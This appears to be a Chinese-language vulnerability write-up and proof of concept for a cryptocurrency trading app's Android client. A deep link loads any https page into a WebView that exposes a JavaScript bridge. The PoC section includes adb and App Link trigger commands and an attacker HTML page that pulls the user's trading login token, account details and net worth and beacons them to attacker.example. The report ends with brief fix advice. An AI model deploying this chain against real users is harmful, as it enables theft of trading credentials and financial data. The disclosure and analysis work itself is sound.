# BTCC App 8.9.98：导出深链 → 任意外部 https 页 → isNative JSBridge 窃取交易 token

> 结论：`com.btcc.hy` 8.9.98 的导出 Activity `Lgw/com/android/ui/af/OneLinkActivity;`
> 会把深链 query 里的 `af_dp` 用 `^https?://` 正则放行后交给内部 WebView 加载，
> 该 WebView **不做 host 白名单**，并且无条件注册了 `isNative` JS 桥。
> 于是任意第三方页面都能在已登录设备上调 `spotToken() / getInfo() / getProfitLossAmount()`。
>
> 证据级别：dex 静态指令级（本环境无 adb/emulator/Android SDK/docker，动态未跑）。
> 下文把「静态已证」与「需动态确认」分开写，别混着当成已跑通。

## 一、前置条件

1. 受害者设备安装 `com.btcc.hy` 8.9.98（versionCode 8998），且**已登录**（真实或 demo 账号）——
   桥注册被 `BoLoginModel.isRealLoginSuccess() || BoLoginModel.isDemoLoginSuccess()` 包裹
   （dex 中表现为 `x1.f()`），未登录时 `window.isNative` 不存在。
2. 验证者有一个可控 HTTPS 站点（任意静态托管即可，必须是 https，正则只放行 http/https）。
3. 静态复核需要 `classes*.dex`（本例 `classes8.dex`）+ 任一种 dex 解析手段
   （自写注解表解析器，或 androguard 4.1.4 的 `AnalyzeDex`）。
   不需要 root / frida / 脱壳（该版本未加固）。

## 二、链路（dex 指令级）

```
implicit VIEW intent / https App Link
  └─> gw.com.android.ui.af.OneLinkActivity.onCreate
        · intent.data.startsWith("btccapp://") 才继续；query 拆成 HashMap
  └─> Lqq/a;->c
        · 取 af_sub1 / af_dp
        · 对候选值跑 ^https?://[...] 正则（命中分支 pc 0x0144）
        · 调 WebPageActivity->E(topActivity, af_dp, ...)（pc 0x0169）
  └─> WebPageActivity.C/F 创建片段 Lgw/com/android/ui/v;
  └─> v.loadView() → Lwww/com/library/view/X5WebView;->loadUrl(String)
        · 无 host 白名单、无 origin 校验
        · 同初始化路径 addJavascriptInterface(new Lgw/com/android/ui/d(...), "isNative")
```

桥类 `Lgw/com/android/ui/d;` 在 dex 注解表上核实：`annotated_methods = 15`，
**15 条 method_annotation 全部是 `Landroid/webkit/JavascriptInterface;`，access 全为 0x1(public)**。
（样本内 code_off，仅供定位，换版本必须重新解析：
`callAppInfoToWeb` 2055548 / `getInfo` 2055576 / `getProfitLossAmount` 2055836 /
`spotToken` 2056072 / `ResultAccountUpdate` 2056160 / `ResultByJs` 2056180 /
`ResultByJsMobi` 2056264 / `ResultSharePoster` 2056284 / `faceToFaceShare` 2056352 /
`getUserAccount` 2056372 / `oneKeyShare` 2056392 / `oneKeyShare2` 2056412 /
`saveBitmap` 2056460 / `toAppPage` 2056560 / `willLoginWith` 2056640）

- `spotToken()` → `GTSTerminal->instance().getLoginToken()`（native，libGW_Terminal.so）
  → `new JSONObject(str).optString("token")`：**交易/行情登录 token**。
- `getInfo()` → `MulUtil->c()`（= 当前登录用户名）+ `GTConfig->getAccountType()`
  + 实名标记（`_locafile path validationrstLogin` / `realAccountLogined`）：**账号与实名状态**。
- `getProfitLossAmount()` → 资产模型的 `total_equity` / `networth`：**净资产**。
- 5 个方法（`ResultAccountUpdate`/`ResultByJsMobi`/`faceToFaceShare`/`getUserAccount`/`oneKeyShare`）
  的 code item `insns_size = 1`、首指令 0x000e，实际是空桩，别把它们算进利用面。

## 三、PoC

### 1) 触发（任选其一）

```bash
# A. 直接 scheme（App 已安装即可，无需 App Link 验证）
adb shell am start -a android.intent.action.VIEW \
  -d "btccapp://open?af_sub1=x&af_dp=https://attacker.example/poc.html" com.btcc.hy

# B. 走已认证的 App Link（autoVerify，assetlinks 已授权本包签名、handle_all_urls 无路径限定）
#    任意路径 + af_sub1/af_dp 由客户端解析；Android 在发 HTTP 前就把整条 URI（含 query）交给 App
adb shell am start -a android.intent.action.VIEW \
  -d "https://btcc-media.onelink.me/any/path?af_sub1=x&af_dp=https://attacker.example/poc.html"

# C. 无 adb 时：把 B 的链接发给受害者（短信/IM/二维码），点击即触发
```

要点：onelink.me 服务端对自造参数可能 404 / 固定模板映射 / 原样回吐（按模板而异），
但本链**不依赖服务端透传**——客户端自己解析 query；最稳的是 A 的 `btccapp://` scheme。

### 2) 攻击者页面（poc.html）

```html
<!doctype html><meta charset="utf-8">
<script>
(function(){
  var out = {href: location.href, hasBridge: !!window.isNative};
  try {
    if (window.isNative) {
      out.token = window.isNative.spotToken ? window.isNative.spotToken() : null;
      out.info  = window.isNative.getInfo ? window.isNative.getInfo() : null;
      out.pl    = window.isNative.getProfitLossAmount ? window.isNative.getProfitLossAmount() : null;
    }
  } catch (e) { out.err = e.message; }
  new Image().src = 'https://attacker.example/collect?d=' + encodeURIComponent(JSON.stringify(out));
})();
</script>
```

```python
# 收数端（自控），看是否收到 token/info/pl
# python3 -m http.server 或任意日志型 endpoint，关注 /collect 的 d 参数
```

### 3) 判据

- 动态（需真机/模拟器）：页面被加载后，`/collect` 收到 `hasBridge:true`，
  `token` 为非空 JSON 串（含 `token` 字段），`info` 含 `account`，`pl` 含资产数值。
- 静态（本轮实际做的）：15 个桥方法全 public + `@JavascriptInterface`；
  `loadUrl` 前无 host 白名单；深链到 `loadUrl` 的调用链完整。
- 旁路（不执行 JS 也有收获）：`IS_INTERNAL_HOST` 默认 `true` 时，`v.onCreate` 会把
  `&account_no=` / `&account=` + `MulUtil.c()`（登录用户名）追加到验证者 URL ——
  页面只靠服务端访问日志就能拿到用户名。

## 四、静态复核步骤（换版本照做）

```bash
# 0) 取包并解出 dex
unzip -o btcc.apk 'classes*.dex' -d apk
ls -l apk/classes*.dex            # 本例目标类在 classes8.dex

# 1) 注解表核实「哪些方法真的是桥方法」（不要只看 annotated_methods_size）
python3 ann_d.py 'Lgw/com/android/ui/d;'
#   期望：fields=1, annotated_methods=15
#         15 行 M ... anns=['Landroid/webkit/JavascriptInterface;'] access=0x1

# 2) 方法体（androguard 4.1.4 或 baksmali）
python3 ag_export.py d            # 导出该类全部方法指令
#   核对 spotToken → GTSTerminal.instance().getLoginToken() → JSONObject.optString("token")
#   核对 getInfo  → MulUtil.c() + GTConfig.getAccountType() + 实名布尔
#   核对 getProfitLossAmount → total_equity / networth

# 3) 深链链
#    OneLinkActivity.onCreate: startsWith("btccapp://") → query HashMap
#    Lqq/a;->c: af_sub1/af_dp + ^https?:// 正则 + 调 WebPageActivity.E
#    Lgw/com/android/ui/v;->loadView → X5WebView.loadUrl(String)，无 host 校验
#    addJavascriptInterface(..., "isNative") 位于同一 WebView 初始化路径，
#    外层条件 = BoLoginModel.isRealLoginSuccess()||isDemoLoginSuccess()
```

## 五、边界与已证伪的分支（别重复走）

- **`saveBitmap(String)` 不是 SSRF**：指令是 `Lsx/a;->b(String)` 按 `,` split →
  `Base64.decode` 成 Bitmap → `rx.f.c(...)` 弹分享框，全程无 URL 打开、无 HTTP 调用。
  「App 侧任意出站请求」这个假设已证伪。
- **5 个空桩方法**不构成能力面（见上）。
- **未登录设备**：桥不注册，`window.isNative` 为 undefined → 本链无效。
- **onelink.me 服务端映射**：三种行为都可能出现，不要拿「服务端 404」判否整条链；
  改用 `btccapp://` scheme 或 App Link 路径直发。
- `willLoginWith(String)` 会 `GTConfig.saveLoginInfo`（SharedPreferences 键 `NameList` 明文）
  并触发 `webToAutoLogin`，理论上可让页面切换 App 登录账号 —— 属推断，未实测，别当已证。

## 六、失败时的常见原因

- 用未登录设备/干净安装测试 → 桥不存在，误判为「漏洞不成立」。
- 深链被浏览器/IM 客户端改写（把 `af_dp` 当普通参数丢弃）→ 换 `adb` 或二维码直发。
- 页面用 http → 正则不放行；必须 https。
- 只 grep `classes.dex` → 桥类常在 `classes8.dex`，必须遍历 `classes*.dex`。
- 拿 `annotated_methods_size` 当方法数 → 必须逐条解析 method_annotation（旧记录曾因
  field 项错位得到 14 条、漏掉 `willLoginWith`）。
- 新版已加 host 白名单 / `shouldOverrideUrlLoading` 拦截 / 桥改为按 origin 注册 →
  该版本结论不迁移，需重新看 dex。

## 七、修复方向（给防守方）

- `loadUrl` 前做 host 白名单（仅自有域），或对深链目的 URL 做严格校验；
- 桥按「已加载页面的 origin」注册，而不是无条件 `addJavascriptInterface`；
- 敏感方法（`spotToken`）加一次性挑战/签名，勿让页面直接取长效 token；
- 导出 Activity 校验调用方，或对 `af_dp` 只允许白名单域名。